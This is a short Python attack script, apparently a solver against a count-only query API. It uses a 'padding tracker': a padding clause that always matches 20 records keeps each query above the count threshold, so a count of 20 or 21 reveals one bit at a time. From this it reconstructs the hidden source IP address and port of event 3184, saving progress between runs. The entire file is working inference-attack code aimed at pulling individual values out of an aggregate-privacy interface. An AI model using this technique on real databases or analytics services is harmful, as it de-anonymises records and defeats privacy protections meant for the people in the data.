"""Padding tracker: recover src ip/port of leak event id 3184, one bit per round.
count([{id:[T,T], cond}, {id:[1,20]}]) = 20 (cond false) or 21 (cond true).
State saved to state.json so the run can resume.
"""
import json, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import q

T = 3184
PAD = {"id": [1, 20]}
PADN = 20
ST = "state.json"


def load():
    if os.path.exists(ST):
        return json.load(open(ST))
    return {"ip_bits": [], "port_lo": 0, "port_hi": 65535}


def save(s):
    json.dump(s, open(ST, "w"))


def ask(cond, label):
    clause = {"id": [T, T]}
    clause.update(cond)
    code, resp, st = q.count([clause, PAD], label)
    c = json.loads(resp).get("count") if code == 200 else None
    print(label, cond, "->", c, flush=True)
    if c == PADN + 1:
        return True
    if c == PADN:
        return False
    raise SystemExit(f"unexpected response {code} {resp}")


def ip_of(bits):
    v = 0
    for b in bits:
        v = (v << 1) | b
    v <<= (32 - len(bits))
    return ".".join(str((v >> s) & 255) for s in (24, 16, 8, 0))


s = load()
while len(s["ip_bits"]) < 32:
    k = len(s["ip_bits"])
    cand = s["ip_bits"] + [0]
    yes = ask({"src_ip": f"{ip_of(cand)}/{k + 1}"}, f"ip_bit{k}")
    s["ip_bits"].append(0 if yes else 1)
    save(s)
while s["port_lo"] < s["port_hi"]:
    mid = (s["port_lo"] + s["port_hi"]) // 2
    yes = ask({"src_port": [s["port_lo"], mid]}, f"port_{s['port_lo']}_{mid}")
    if yes:
        s["port_hi"] = mid
    else:
        s["port_lo"] = mid + 1
    save(s)
ip = ip_of(s["ip_bits"])
print("RESULT", f"{ip}:{s['port_lo']}", flush=True)
s["result"] = f"{ip}:{s['port_lo']}"
save(s)
